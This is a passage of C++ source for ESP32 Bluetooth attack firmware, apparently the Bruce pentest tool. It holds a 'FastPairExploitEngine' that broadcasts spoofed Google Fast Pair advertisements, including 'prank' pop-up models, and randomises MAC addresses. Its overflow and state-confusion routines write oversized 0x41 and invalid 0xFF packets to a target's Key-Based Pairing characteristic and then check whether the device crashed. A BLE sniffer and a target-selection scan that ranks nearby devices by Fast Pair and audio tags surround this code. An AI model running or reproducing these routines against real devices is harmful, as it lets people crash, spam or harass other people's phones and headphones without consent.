        case FP_POPUP_CUSTOM: return selectCustomModel();
        default: return randomRegularModel();
    }
}

uint32_t FastPairExploitEngine::randomRegularModel() {
    int regularModels[] = {0x000047, 0x000048, 0x00000A, 0x0000F0, 0x000006};
    return regularModels[random(sizeof(regularModels) / sizeof(regularModels[0]))];
}

uint32_t FastPairExploitEngine::randomFunModel() {
    int funModels[] = {0xF00100, 0xF00101, 0xF00103, 0xF00104, 0xF00105};
    return funModels[random(sizeof(funModels) / sizeof(funModels[0]))];
}

uint32_t FastPairExploitEngine::randomPrankModel() {
    int prankModels[] = {0xF01011, 0xF38C02, 0xF00106};
    return prankModels[random(sizeof(prankModels) / sizeof(prankModels[0]))];
}

uint32_t FastPairExploitEngine::selectCustomModel() { return 0x000047; }

void FastPairExploitEngine::createFastPairAdvertisement(uint8_t *buffer, uint32_t modelId) {
    buffer[0] = 0x03;
    buffer[1] = 0x03;
    buffer[2] = 0x2C;
    buffer[3] = 0xFE;
    buffer[4] = 0x06;
    buffer[5] = 0x16;
    buffer[6] = 0x2C;
    buffer[7] = 0xFE;
    buffer[8] = (modelId >> 16) & 0xFF;
    buffer[9] = (modelId >> 8) & 0xFF;
    buffer[10] = modelId & 0xFF;
    buffer[11] = 0x02;
    buffer[12] = 0x0A;
    buffer[13] = 0xC3;
}

String FastPairExploitEngine::getDeviceTypeFromModelId(uint32_t modelId) {
    String type = bleFastPairType(modelId);
    return type.length() ? type : String("Unknown");
}

bool FastPairExploitEngine::testServiceDiscovery(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    BLEAttackManager bleManager;
    bleManager.prepareForConnection();

    NimBLEClient *pClient = nullptr;
    if (!bleManager.connectToDevice(target, &pClient, false)) return false;

    NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0xFE2C));
    bool hasService = (pService != nullptr);

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    bleManager.cleanupAfterAttack();
    return hasService;
}

bool FastPairExploitEngine::testCharacteristicAccess(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    BLEAttackManager bleManager;
    bleManager.prepareForConnection();

    NimBLEClient *pClient = nullptr;
    if (!bleManager.connectToDevice(target, &pClient, false)) return false;

    NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0xFE2C));
    if (!pService) {
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        bleManager.cleanupAfterAttack();
        return false;
    }

    NimBLERemoteCharacteristic *pChar = findKBPCharacteristic(pService);
    bool hasAccess = (pChar != nullptr && pChar->canWrite());

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    bleManager.cleanupAfterAttack();
    return hasAccess;
}

bool FastPairExploitEngine::testBufferOverflow(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    BLEAttackManager bleManager;
    bleManager.prepareForConnection();

    NimBLEClient *pClient = nullptr;
    if (!bleManager.connectToDevice(target, &pClient, true)) return false;

    NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0xFE2C));
    if (!pService) {
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        bleManager.cleanupAfterAttack();
        return false;
    }

    NimBLERemoteCharacteristic *pChar = findKBPCharacteristic(pService);
    if (!pChar) {
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        bleManager.cleanupAfterAttack();
        return false;
    }

    uint8_t testPacket[128];
    memset(testPacket, 0x41, sizeof(testPacket));
    testPacket[0] = 0x00;
    testPacket[1] = 0x00;

    bool readable = pChar->canRead();
    bool sent = pChar->writeValue(testPacket, sizeof(testPacket), true);

    // A crash can only be inferred when the characteristic was readable before
    // the write and stops responding (or the link drops) afterwards.
    bool crashed = !pClient->isConnected();
    if (!crashed && readable) {
        try {
            pChar->readValue();
        } catch (...) { crashed = true; }
    }

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    bleManager.cleanupAfterAttack();
    return sent && crashed;
}

bool FastPairExploitEngine::testStateConfusion(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    BLEAttackManager bleManager;
    bleManager.prepareForConnection();

    NimBLEClient *pClient = nullptr;
    if (!bleManager.connectToDevice(target, &pClient, true)) return false;

    NimBLERemoteService *pService = pClient->getService(NimBLEUUID((uint16_t)0xFE2C));
    if (!pService) {
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        bleManager.cleanupAfterAttack();
        return false;
    }

    NimBLERemoteCharacteristic *pChar = findKBPCharacteristic(pService);
    if (!pChar) {
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        bleManager.cleanupAfterAttack();
        return false;
    }

    bool anySent = false;
    uint8_t invalidPacket[10] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

    bool readable = pChar->canRead();
    for (int i = 0; i < 5; i++) {
        bool sent = pChar->writeValue(invalidPacket, sizeof(invalidPacket), true);
        if (sent) anySent = true;
        delay(50);
    }

    // Same rule as the overflow test: only a lost link or a characteristic that
    // used to answer and no longer does counts as a crash.
    bool crashed = !pClient->isConnected();
    if (!crashed && readable) {
        try {
            pChar->readValue();
        } catch (...) { crashed = true; }
    }

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    bleManager.cleanupAfterAttack();
    return anySent && crashed;
}

void FastPairExploitEngine::logExploitResult(NimBLEAddress target, FastPairExploitType type, bool success) {
    String exploitName;
    switch (type) {
        case FP_EXPLOIT_MEMORY_CORRUPTION: exploitName = "Memory Corruption"; break;
        case FP_EXPLOIT_STATE_CONFUSION: exploitName = "State Confusion"; break;
        case FP_EXPLOIT_CRYPTO_OVERFLOW: exploitName = "Crypto Overflow"; break;
        case FP_EXPLOIT_HANDSHAKE_FAULT: exploitName = "Handshake Fault"; break;
        case FP_EXPLOIT_RAPID_CONNECTION: exploitName = "Rapid Connection"; break;
        case FP_EXPLOIT_ALL: exploitName = "All Exploits"; break;
    }

    Serial.println(
        String("FastPair Exploit: ") + exploitName + " | Target: " + target.toString().c_str() +
        " | Success: " + (success ? "YES" : "NO")
    );
}

void FastPairExploitEngine::generateRandomMac(uint8_t *mac) {
    esp_fill_random(mac, 6);
    // mac[] is MSB-first. A BLE random *static* address has its two most
    // significant bits set, so the mask belongs on mac[0]. The old
    // (mac[0] & 0xFE) | 0x02 produced a non-resolvable private address, which the
    // controller refuses to advertise with.
    mac[0] = (mac[0] & 0x3F) | 0xC0;
}

// Applies a random static address to the advertising instance. Mirrors
// ble_spam's bleSpamSetMac(): ble_hs_id_set_rnd() takes the address
// little-endian, and the own-address type must be RANDOM or the call is ignored.
static void bleSuiteApplyRandomAddress(const uint8_t *mac) {
#ifdef CONFIG_BT_NIMBLE_ENABLED
    uint8_t addr_le[6];
    addr_le[0] = mac[5];
    addr_le[1] = mac[4];
    addr_le[2] = mac[3];
    addr_le[3] = mac[2];
    addr_le[4] = mac[1];
    addr_le[5] = (mac[0] & 0x3F) | 0xC0;
    ble_hs_id_set_rnd(addr_le);
    NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
#else
    uint8_t addr[6];
    memcpy(addr, mac, 6);
    addr[5] |= 0xC0;
    esp_ble_gap_set_rand_addr(addr);
#endif
}

//=============================================================================
// v3.1: BLE Sniffer - FIXED: Always init
//=============================================================================

struct SnifferPacket {
    String address;
    String name;
    int rssi;
    std::vector<uint8_t> payload;
    String payloadHex;
    String timestamp;
    int channel;
};

static std::vector<SnifferPacket> snifferPackets;
static bool snifferRunning = false;
static int snifferPacketCount = 0;

static String payloadToHex(const std::vector<uint8_t> &payload) {
    String hex = "";
    for (size_t i = 0; i < payload.size(); i++) {
        if (payload[i] < 0x10) hex += "0";
        hex += String(payload[i], HEX);
        if (i < payload.size() - 1) hex += " ";
        if ((i + 1) % 16 == 0 && i < payload.size() - 1) hex += "\n";
    }
    return hex;
}

static String parseManufacturerData(const std::vector<uint8_t> &payload) {
    if (payload.size() < 2) return "Unknown";

    uint16_t companyId = (payload[1] << 8) | payload[0];
    String info = "Company: 0x" + String(companyId, HEX) + " ";

    switch (companyId) {
        case 0x004C: info += "(Apple)"; break;
        case 0x0075: info += "(Samsung)"; break;
        case 0xFE2C: info += "(Google FastPair)"; break;
        case 0x0600: info += "(Microsoft)"; break;
        case 0x0006: info += "(Microsoft)"; break;
        case 0x0045: info += "(Nintendo)"; break;
        case 0x000A: info += "(CSR)"; break;
        case 0x0010: info += "(Broadcom)"; break;
        case 0x0011: info += "(Marvell)"; break;
        case 0x0012: info += "(TI)"; break;
        case 0x0014: info += "(Infineon)"; break;
        case 0x0015: info += "(STMicro)"; break;
        case 0x0016: info += "(Renesas)"; break;
        case 0x0019: info += "(Nordic)"; break;
        case 0x0022: info += "(Dialog)"; break;
        default: info += "(Unknown)";
    }

    if (payload.size() >= 4) {
        if (companyId == 0x004C) {
            uint8_t type = payload[2];
            uint8_t subtype = payload[3];
            if (type == 0x07 && subtype == 0x19) info += " Continuity";
            else if (type == 0x04 && subtype == 0x04) info += " Continuity Action";
            else if (type == 0x0F && subtype == 0x05) info += " Nearby Action";
            else if (type == 0x10 && subtype == 0x14) info += " iBeacon";
        } else if (companyId == 0x0075) {
            if (payload[2] == 0x42 && payload[3] == 0x09) info += " Galaxy Buds";
            else if (payload[2] == 0x01 && payload[3] == 0x00) info += " Galaxy Watch";
        } else if (companyId == 0xFE2C && payload.size() >= 5) {
            uint32_t modelId = ((uint32_t)payload[2] << 16) | ((uint32_t)payload[3] << 8) | payload[4];
            info += " Model: 0x" + String(modelId, HEX);
            String modelName = bleFastPairName(modelId);
            if (modelName.length()) info += " (" + modelName + ")";
        }
    }
    return info;
}

void BLE_Sniffer() {
    // FIX: Always init - handles case where stack was deinit'd by another module
    BLEStateManager::initBLE("BruceSniffer", ESP_PWR_LVL_P9);
    NimBLEScan *pScan = nullptr;
    bool firstRun = true;
    bool redraw = true;

    while (true) {
        if (redraw) {
            drawMainBorderWithTitle("BLE SNIFFER");
            padprintln("");
            padprintln("Press [SEL] to start/stop capture");
            padprintln("Press [ESC] to exit");
            padprintln("");
            padprintln("Status: READY");
            redraw = false;
        }
        if (check(EscPress)) {
            if (pScan) {
                pScan->stop();
                pScan->clearResults();
                pScan = nullptr;
            }
            break;
        }

        bool isSelPressed = check(SelPress);
        if (isSelPressed && snifferPacketCount == 0) {
            if (firstRun) {
                BLEStateManager::initBLE("BruceSniffer", ESP_PWR_LVL_P9);
                pScan = NimBLEDevice::getScan();
                if (!pScan) {
                    displayError("Failed to init scanner");
                    return;
                }
                pScan->setActiveScan(true);
                pScan->setInterval(SCAN_INT);
                pScan->setWindow(SCAN_WINDOW);
                pScan->setDuplicateFilter(false);
                pScan->setMaxResults(0xFF);
                firstRun = false;
            }
            snifferPacketCount = 0;
            snifferPackets.clear();

            padprintln("Status: CAPTURING...");

            NimBLEScanResults results = pScan->getResults(10 * 1000, true);

            for (int i = 0; i < results.getCount(); i++) {
                const NimBLEAdvertisedDevice *device = results.getDevice(i);
                SnifferPacket packet;
                packet.address = String(device->getAddress().toString().c_str());
                packet.name = bleAdvertisementLabel(device);
                if (packet.name.isEmpty()) packet.name = "Unknown";
                packet.rssi = device->getRSSI();
                packet.timestamp = String(millis() / 1000);

                std::string manufData = device->getManufacturerData();
                packet.payload.assign(manufData.begin(), manufData.end());
                packet.payloadHex = payloadToHex(packet.payload);
                packet.channel = 37 + (i % 3);

                snifferPackets.push_back(packet);
                snifferPacketCount++;
            }

            pScan->stop();
            drawMainBorderWithTitle("BLE SNIFFER");
            padprintln("");
            padprintln("Status: DONE");
            padprintln("Captured: " + String(snifferPacketCount) + " packets");
            padprintln("");
            padprintln("[SEL]  - view packets");
            padprintln("[NEXT] - save to SD/LittleFS");
            padprintln("[ESC]  - exit");
        }

        if (isSelPressed && snifferPacketCount > 0) {
            int selected = 0;
            int scrollOffset = 0;
            bool viewing = true;

            while (viewing) {
                int y = BORDER_PAD_Y + FM * LH + 4;
                const int lineH = max(14, tftHeight / 12);
                const int visibleItems = (tftHeight - y - 50) / lineH;
                if (check(EscPress)) {
                    viewing = false;
                    redraw = true; // main screen
                    break;
                }

                if (redraw) {
                    tft.fillScreen(bruceConfig.bgColor);
                    drawMainBorderWithTitle("CAPTURED PACKETS");

                    tft.setTextSize(FP);
                    tft.setTextColor(TFT_CYAN, bruceConfig.bgColor);
                    tft.setCursor(10, y);
                    tft.println("Packets: " + String(snifferPacketCount));
                    y += lineH;

                    for (int i = 0; i < visibleItems && (scrollOffset + i) < snifferPacketCount && i < 5;
                         i++) {
                        int idx = scrollOffset + i;
                        SnifferPacket &pkt = snifferPackets[idx];
                        bool selectedItem = (idx == selected);
                        uint16_t fg = selectedItem ? bruceConfig.bgColor : TFT_WHITE;
                        uint16_t bg = selectedItem ? bruceConfig.priColor : bruceConfig.bgColor;

                        tft.fillRect(10, y, tftWidth - 20, lineH - 2, bg);
                        tft.setTextColor(fg, bg);
                        String display = String(idx + 1) + ". " + pkt.name + " | " + pkt.address + " | " +
                                         String(pkt.rssi) + "dB";
                        if (display.length() > 35) display = display.substring(0, 32) + "...";
                        tft.drawString(display, 15, y + 2, 1);
                        y += lineH;
                    }

                    if (snifferPacketCount > visibleItems) {
                        tft.setTextColor(TFT_CYAN, bruceConfig.bgColor);
                        tft.setCursor(tftWidth - 30, BORDER_PAD_Y + FM * LH + 4 + lineH);
                        if (scrollOffset > 0)
                            tft.drawString("^", tftWidth - 25, BORDER_PAD_Y + FM * LH + 4 + lineH, 1);
                        if (scrollOffset + visibleItems < snifferPacketCount) {
                            tft.drawString(
                                "v", tftWidth - 25, BORDER_PAD_Y + FM * LH + 4 + lineH * (visibleItems - 1), 1
                            );
                        }
                    }

                    tft.setTextColor(TFT_DARKGREY, bruceConfig.bgColor);
                    tft.setCursor(10, tftHeight - 20);
                    tft.drawString(
                        "PREV/NEXT: Navigate  SEL: View Details  ESC: Back", 10, tftHeight - 20, 1
                    );
                    redraw = false; // view screen
                    TouchFooter();
                }

                if (check(NextPress)) {
                    if (selected < snifferPacketCount - 1) {
                        selected++;
                        if (selected >= scrollOffset + visibleItems) {
                            scrollOffset = selected - visibleItems + 1;
                        }
                    }
                    redraw = true; // view screen
                }
                if (check(PrevPress)) {
                    if (selected > 0) {
                        selected--;
                        if (selected < scrollOffset) { scrollOffset = selected; }
                    }
                    redraw = true; // view screen
                }
                if (check(SelPress)) {
                    SnifferPacket &pkt = snifferPackets[selected];

                    drawMainBorderWithTitle("PACKET DETAILS");
                    int dy = BORDER_PAD_Y + FM * LH + 4;
                    int dlh = max(12, tftHeight / 14);
                    tft.setTextSize(FP);
                    tft.setTextColor(TFT_WHITE, bruceConfig.bgColor);

                    tft.setCursor(10, dy);
                    tft.println("Device: " + pkt.name);
                    dy += dlh;
                    tft.println("Address: " + pkt.address);
                    dy += dlh;
                    tft.println("RSSI: " + String(pkt.rssi) + " dBm");
                    dy += dlh;
                    tft.println("Channel: " + String(pkt.channel));
                    dy += dlh;
                    tft.println("Timestamp: " + pkt.timestamp + "s");
                    dy += dlh;
                    tft.println("Payload (" + String(pkt.payload.size()) + " bytes):");
                    dy += dlh;

                    String parsed = parseManufacturerData(pkt.payload);
                    tft.setTextColor(TFT_CYAN, bruceConfig.bgColor);
                    tft.println(parsed);
                    dy += dlh;

                    tft.setTextColor(TFT_GREEN, bruceConfig.bgColor);
                    String hexDump = pkt.payloadHex;
                    if (hexDump.length() > 400) hexDump = hexDump.substring(0, 400) + "...\n(truncated)";
                    tft.println(hexDump);

                    tft.setTextColor(TFT_DARKGREY, bruceConfig.bgColor);
                    tft.setCursor(10, tftHeight - 20);
                    tft.drawString("Press any key to continue", 10, tftHeight - 20, 1);

                    while (!check(EscPress) && !check(SelPress) && !check(PrevPress) && !check(NextPress)) {
                        vTaskDelay(pdMS_TO_TICKS(20));
                    }
                    redraw = true; // view screen
                }
                vTaskDelay(pdMS_TO_TICKS(20));
            }
            redraw = true; // main screen
        }

        if (check(NextPress) && snifferPacketCount > 0) {
            FS *fs = nullptr;
            String storageType = "";

            if (getFsStorage(fs) && fs == &SD) {
                storageType = "SD";
            } else if (setupLittleFS()) {
                fs = &LittleFS;
                storageType = "LittleFS";
            }

            if (fs && !storageType.isEmpty()) {
                if (!fs->exists("/BruceSniffer")) fs->mkdir("/BruceSniffer");

                String filename = "/BruceSniffer/sniffer_" + String(millis()) + ".txt";
                File file = fs->open(filename, FILE_WRITE);
                if (file) {
                    file.println("=== BLE SNIFFER CAPTURE ===");
                    file.println("Timestamp: " + String(millis()));
                    file.println("Total packets: " + String(snifferPacketCount));
                    file.println("");

                    for (size_t i = 0; i < snifferPackets.size(); i++) {
                        SnifferPacket &pkt = snifferPackets[i];
                        file.printf(
                            "[%d] %s | %s | %d dBm | Ch:%d\n",
                            i + 1,
                            pkt.name.c_str(),
                            pkt.address.c_str(),
                            pkt.rssi,
                            pkt.channel
                        );
                        file.print("  Payload: ");
                        for (size_t j = 0; j < pkt.payload.size(); j++) {
                            file.printf("%02X ", pkt.payload[j]);
                            if ((j + 1) % 16 == 0) file.print("\n  ");
                        }
                        file.println("\n");
                    }
                    file.close();
                    displaySuccess("Saved to " + storageType);
                } else {
                    displayError("Failed to save");
                }
            } else {
                displayError("No storage available");
            }
            bleSuiteDelayEsc(1000);
            redraw = true; // main screen
        }

        vTaskDelay(pdMS_TO_TICKS(20));
    }
}

//=============================================================================
// Target Selection Functions
//=============================================================================

// Fills `scannerData` with a fresh scan and resolves GATT names for the
// devices that advertise none. Selection UI lives in the callers, so a
// multi-select or an attack can reuse the same scan instead of rescanning.
static bool bleScanDevices(const char *title) {
    // Simple memory check - if heap is low, warn but continue
    if (heap_caps_get_free_size(MALLOC_CAP_DEFAULT) < 10000) {
        displayError("Low memory, scan may be unstable", true);
        // Don't return - let the user decide
    }

    // Each attack starts from a fresh scan. Keeping the previous list made the
    // user pick devices that were no longer advertising, which then failed to
    // connect.
    scannerData.clear();
    g_selectedDevice.address = "";
    g_selectedDevice.name = "";
    g_selectedDevice.addressType = BLE_ADDR_PUBLIC;

    bool bleWasActiveBefore = BLEConnected || (BLEDevice::getServer() != nullptr);
#if !defined(LITE_VERSION)
    bleWasActiveBefore =
        bleWasActiveBefore || BLEStateManager::isBLEActive() || BLEStateManager::getActiveClientCount() > 0;
#endif

    // FIX: Always call initBLE - it handles the case where stack was deinit'd
    if (!BLEStateManager::initBLE("Bruce-Scanner", ESP_PWR_LVL_P9)) {
        displayError("Failed to init BLE");
        return false;
    }

    if (g_pBLEScan == nullptr) {
        g_pBLEScan = NimBLEDevice::getScan();
        if (!g_pBLEScan) {
            displayError("Failed to get scanner");
            return false;
        }
        g_pBLEScan->setActiveScan(true);
        g_pBLEScan->setInterval(SCAN_INT);
        g_pBLEScan->setWindow(SCAN_WINDOW);
        g_pBLEScan->setDuplicateFilter(false);
    }

    // Clear previous results before scanning
    g_pBLEScan->clearResults();

    BleUiGeom sg = bleUiGeom();
    drawMainBorderWithTitle(title);
    tft.setTextSize(FP);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.drawString("Scanning for devices...", sg.listL, sg.top, 1);

    int scanTime = ACTIVE_SCAN_TIME;
    if (heap_caps_get_free_size(MALLOC_CAP_DEFAULT) < 15000) scanTime = 5;
    if (scanTime < 4) scanTime = 4;

    // One continuous active scan for the whole window. The old code ran an
    // active scan and then a passive one, but getResults(duration, false) clears
    // the result vector on every call, so the second scan threw away everything
    // the first one found. This is why the list looked short and why a device
    // could show a name on one attempt and a bare MAC on the next.
    g_pBLEScan->setActiveScan(true);
    g_pBLEScan->setDuplicateFilter(false);
    g_pBLEScan->setMaxResults(0xFF);

    tft.setTextColor(bleDim(), bruceConfig.bgColor);
    int statusY = sg.top + sg.rowH;

    try {
        if (!g_pBLEScan->start(scanTime * 1000, false)) {
            displayError("BLE scan failed to start");
            return false;
        }

        uint32_t started = millis();
        uint32_t lastPaint = 0;
        while (g_pBLEScan->isScanning()) {
            uint32_t elapsed = millis() - started;
            // Tenths of a second: a per-second countdown looks frozen on a 300 Hz
            // panel while the "found" counter underneath keeps moving.
            if (millis() - lastPaint > 100) {
                lastPaint = millis();
                uint32_t total = (uint32_t)scanTime * 1000;
                uint32_t leftMs = (elapsed < total) ? (total - elapsed) : 0;
                // Live counter: the number of devices keeps climbing while the
                // window counts down, so a short list is visibly a range problem
                // instead of looking like a finished scan.
                String line = String("Scanning ") + String(leftMs / 1000) + "." +
                              String((leftMs % 1000) / 100) + "s left - " +
                              String((int)g_pBLEScan->getResults().getCount()) + " found";
                tft.fillRect(sg.listL, statusY, sg.listW, 8 * FP + 2, bruceConfig.bgColor);
                tft.setTextColor(bleDim(), bruceConfig.bgColor);
                tft.drawString(bleFit(line, sg.listW), sg.listL, statusY, 1);
            }
            if (check(EscPress)) { g_pBLEScan->stop(); break; }
            vTaskDelay(pdMS_TO_TICKS(50));
        }

        BLEScanResults results = g_pBLEScan->getResults();
        for (int i = 0; i < results.getCount(); i++) {
            const NimBLEAdvertisedDevice *device = results.getDevice(i);
            if (!device) continue;

            String address = String(device->getAddress().toString().c_str());
            // "" means "no identity yet" — not the raw MAC. Storing the MAC here
            // made the device compare equal to an already-resolved one, so it was
            // skipped by the GATT pass and stayed a bare address forever.
            String name = bleAdvertisementLabel(device, false);
            int rssi = device->getRSSI();
            if (rssi == 0) rssi = -100;

            bool fastPair = false, hasHFP = false;
            uint8_t deviceType = 0;

            // Iterate every advertised UUID: the old single-UUID check missed
            // FastPair/HFP tags whenever another service appeared first.
            int svcCount = device->getServiceUUIDCount();
            for (int s = 0; s < svcCount; s++) {
                std::string uuidStr = device->getServiceUUID(s).toString();
                if (uuidStr.find("fe2c") != std::string::npos) fastPair = true;
                if (uuidStr.find("111e") != std::string::npos || uuidStr.find("111f") != std::string::npos)
                    hasHFP = true;
                if (uuidStr.find("110e") != std::string::npos || uuidStr.find("110f") != std::string::npos)
                    deviceType |= 0x01;
                if (uuidStr.find("1812") != std::string::npos) deviceType |= 0x02;
            }

            scannerData.addDevice(
                name, address, rssi, fastPair, hasHFP, deviceType, device->getAddressType()
            );
        }
    } catch (...) {
        displayError("BLE scan error");
        if (g_pBLEScan) { g_pBLEScan->clearResults(); }
        return false;
    }

    if (g_pBLEScan) {
        if (g_pBLEScan->isScanning()) g_pBLEScan->stop();
        g_bleScanActive = false;
    }

    // Devices that advertise no name are the common case. Read the standard
    // GATT Device Name / Model Number from a few of them so the list shows the
    // real product instead of a bare MAC. Bounded so the scan stays usable.
    //
    // The controller is still winding the scan down when this loop starts, and a
    // connect issued in that window fails often enough to look random: the same
    // device would resolve on one attempt and not the next. Let it settle first.
    // Rank unnamed GATT lookup candidates by strongest RSSI so nearby phones and
    // wearables resolve reliably instead of timing out on -95 dBm beacons.
    const int MAX_NAME_LOOKUPS = 16;
    int lookedUp = 0;
    if (heap_caps_get_free_size(MALLOC_CAP_DEFAULT) > 20000) {
        vTaskDelay(pdMS_TO_TICKS(120));
        std::vector<size_t> unnamedIdx;
        for (size_t i = 0; i < scannerData.deviceAddresses.size(); i++) {
            bool unnamed = scannerData.deviceNames[i].length() == 0 ||
                           scannerData.deviceNames[i] == scannerData.deviceAddresses[i] ||
                           bleLabelIsGeneric(scannerData.deviceNames[i]);
            if (!unnamed) continue;
            NimBLEAddress addr(
                std::string(scannerData.deviceAddresses[i].c_str()), scannerData.deviceAddressTypes[i]
            );
            String cached = bleCacheLookupName(addr);
            if (cached.length() && !bleLabelIsGeneric(cached)) {
                scannerData.setDeviceName(i, cached);
                continue;
            }
            if (i < scannerData.deviceRssi.size() && scannerData.deviceRssi[i] > -92) {
                unnamedIdx.push_back(i);
            }
        }
        std::sort(unnamedIdx.begin(), unnamedIdx.end(), [&](size_t a, size_t b) {
            return scannerData.deviceRssi[a] > scannerData.deviceRssi[b];
        });

        const int planned = min((int)unnamedIdx.size(), MAX_NAME_LOOKUPS);
        for (int k = 0; k < planned; k++) {
            size_t i = unnamedIdx[k];
            if (check(EscPress)) break;

            String gattName, model, vendor;
            NimBLEAddress addr(
                std::string(scannerData.deviceAddresses[i].c_str()), scannerData.deviceAddressTypes[i]
            );
            showAttackProgress(
                String("Reading name " + String(lookedUp + 1) + "/" + String(planned) + "...")
                    .c_str(),
                TFT_WHITE
            );
            if (bleResolveGattIdentity(addr, gattName, model, vendor)) {
                String label = gattName;
                if (!label.length()) label = model;
                // GATT often exposes only Manufacturer Name. Keep it distributive
                // so it stays honestly generic (and gets a MAC tail at display).
                if (!label.length() && vendor.length()) label = vendor + " device";
                if (label.length()) scannerData.setDeviceName(i, label);
            }
            lookedUp++;
        }
    }

    // Everything that still has no identity gets an honest label now that GATT
    // has had its chance: a bare MAC in the list looks like a lookup that
    // failed, when in truth the device advertises nothing and refuses reads.
    for (size_t i = 0; i < scannerData.deviceAddresses.size(); i++) {
        if (scannerData.deviceNames[i].length() == 0 ||
            scannerData.deviceNames[i] == scannerData.deviceAddresses[i]) {
            String tail = bleShortMacTail(scannerData.deviceAddresses[i]);
            scannerData.setDeviceName(
                i,
                (scannerData.deviceAddressTypes[i] != BLE_ADDR_PUBLIC ? "Random device " : "BLE device ") + tail
            );
        }
    }

    DeviceSnapshot *snapshot = scannerData.getSnapshot();
    if (!snapshot || snapshot->count == 0) {
        displayWarning("No BLE devices in range", true);
        return false;
    }
    return true;
}

String selectTargetFromScan(const char *title) {
    if (!bleScanDevices(title)) return "";

    DeviceSnapshot *snapshot = scannerData.getSnapshot();
    if (!snapshot || snapshot->count == 0) return "";

    // size_t deviceCount = snapshot->count;
    size_t deviceCount = scannerData.deviceAddresses.size();

    for (size_t i = 0; i < deviceCount - 1; i++) {
        for (size_t j = i + 1; j < deviceCount; j++) {
            bool swapNeeded = false;
            if (snapshot->fastPair[j] && !snapshot->fastPair[i]) swapNeeded = true;
            else if (snapshot->fastPair[j] == snapshot->fastPair[i] && snapshot->rssi[j] > snapshot->rssi[i])
                swapNeeded = true;

            if (swapNeeded) {
                std::swap(snapshot->names[i], snapshot->names[j]);
                std::swap(snapshot->addresses[i], snapshot->addresses[j]);
                std::swap(snapshot->rssi[i], snapshot->rssi[j]);

                bool tempFast = snapshot->fastPair[i];
                snapshot->fastPair[i] = snapshot->fastPair[j];
                snapshot->fastPair[j] = tempFast;

                bool tempHfp = snapshot->hfp[i];
                snapshot->hfp[i] = snapshot->hfp[j];
                snapshot->hfp[j] = tempHfp;

                std::swap(snapshot->types[i], snapshot->types[j]);
                std::swap(snapshot->addressTypes[i], snapshot->addressTypes[j]);
            }
        }
    }

    // One row per device: ordinal, name, MAC tail, capability tags and a signal
    // meter. Tags reserve their width before the name is measured, so a long
    // name can no longer push the vulnerability markers off screen.
    BleRowDrawer deviceRow = [snapshot](int idx, int x, int y, int w, bool sel) {
        uint16_t fg = sel ? bruceConfig.bgColor : bruceConfig.priColor;
        uint16_t bg = sel ? bruceConfig.priColor : bruceConfig.bgColor;
        uint16_t dim = sel ? bruceConfig.bgColor : bleDim();
        const int cw = FP * LW;
        tft.setTextSize(FP);

        // the ordinal is the ID the list never had
        tft.setTextColor(fg, bg);
        tft.drawString(String(idx + 1), x, y, 1);
        int cur = x + 3 * cw;
        int right = x + w;

        bleDrawRssi(right - 11, y, snapshot->rssi[idx], fg);
        right -= 15;

        String tags;
        if (snapshot->fastPair[idx]) tags += " FP";
        if (snapshot->hfp[idx]) tags += " HFP";
        if (snapshot->types[idx] & 0x01) tags += " AUD";
        if (snapshot->types[idx] & 0x02) tags += " HID";
        if (tags.length()) {
            int tw = tft.textWidth(tags.c_str());
            tft.setTextColor(sel ? bruceConfig.bgColor : bleAccent(), bg);
            tft.drawString(tags, right - tw, y, 1);
            right -= tw + 2;
        }

        // last two MAC octets tell apart devices advertising the same name
        String mac = snapshot->addresses[idx];
        String name = snapshot->names[idx];
        String tail = (mac.length() >= 5) ? mac.substring(mac.length() - 5) : mac;
        int tailW = name.equalsIgnoreCase(mac) ? 0 : tft.textWidth(tail.c_str()) + 4;
        if (right - cur < tailW + 8 * cw) tailW = 0; // too narrow, the name wins

        tft.setTextColor(fg, bg);
        tft.drawString(bleFit(name, right - cur - tailW), cur, y, 1);
        if (tailW) {
            tft.setTextColor(dim, bg);
            tft.drawRightString(tail, right, y, 1);
        }
    };

    int selectedIdx = 0;
    bool exitLoop = false;

    while (!exitLoop) {
        int chosen = bleListLoop(
            "Select Device", (int)deviceCount, "SEL pick  ESC back", deviceRow, &selectedIdx
        );
        if (chosen < 0) {
            exitLoop = true;
        } else {
            selectedIdx = chosen;
            String selectedMAC = snapshot->addresses[selectedIdx];
            String selectedName = snapshot->names[selectedIdx];

            selectedMAC.trim();
            selectedMAC.toUpperCase();

            g_selectedDevice.address = selectedMAC;
            g_selectedDevice.name = selectedName;
            g_selectedDevice.rssi = snapshot->rssi[selectedIdx];
            g_selectedDevice.hasFastPair = snapshot->fastPair[selectedIdx];
            g_selectedDevice.hasHFP = snapshot->hfp[selectedIdx];
            g_selectedDevice.deviceType = snapshot->types[selectedIdx];
            g_selectedDevice.addressType = snapshot->addressTypes[selectedIdx];

            String returnMac = selectedMAC;
            returnMac.trim();

            return returnMac;
        }
        delay(50);
    }

    return "";
}

